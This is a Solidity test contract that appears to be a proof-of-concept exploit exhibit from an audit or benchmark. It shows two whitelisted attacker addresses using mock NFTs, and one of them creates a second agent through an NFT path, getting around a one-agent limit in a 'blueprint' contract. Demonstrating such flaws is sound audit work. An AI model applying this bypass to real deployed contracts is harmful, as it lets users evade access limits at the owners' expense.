// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L06_r1 is ExhibitHarness {
    MockERC721 internal nft;

    address internal constant ATTACKER_A = address(0xA11CE1);
    address internal constant ATTACKER_B = address(0xB0B);

    bytes32 internal constant PROJECT_A = bytes32(uint256(1));
    bytes32 internal constant PROJECT_B = bytes32(uint256(2));
    bytes32 internal constant PROJECT_B2 = bytes32(uint256(3));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_multi_account", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        blueprint.addWhitelistAddress(ATTACKER_A);
        blueprint.addWhitelistAddress(ATTACKER_B);

        nft.mint(ATTACKER_A, 1);
        nft.mint(ATTACKER_B, 2);
        nft.mint(ATTACKER_B, 3);

        vm.prank(ATTACKER_A);
        blueprint.createAgentWithWhitelistUsers(PROJECT_A, "base64", address(0), "url", 1);

        vm.prank(ATTACKER_B);
        blueprint.createAgentWithWhitelistUsers(PROJECT_B, "base64", address(0), "url", 2);

        uint256 beforeCount = blueprint.totalDeploymentRequest();

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJECT_B2,
            "base64",
            address(0),
            "url",
            3
        );

        vm.prank(ATTACKER_B);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);

        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), beforeCount + 1, "second agent not created");
    }
}
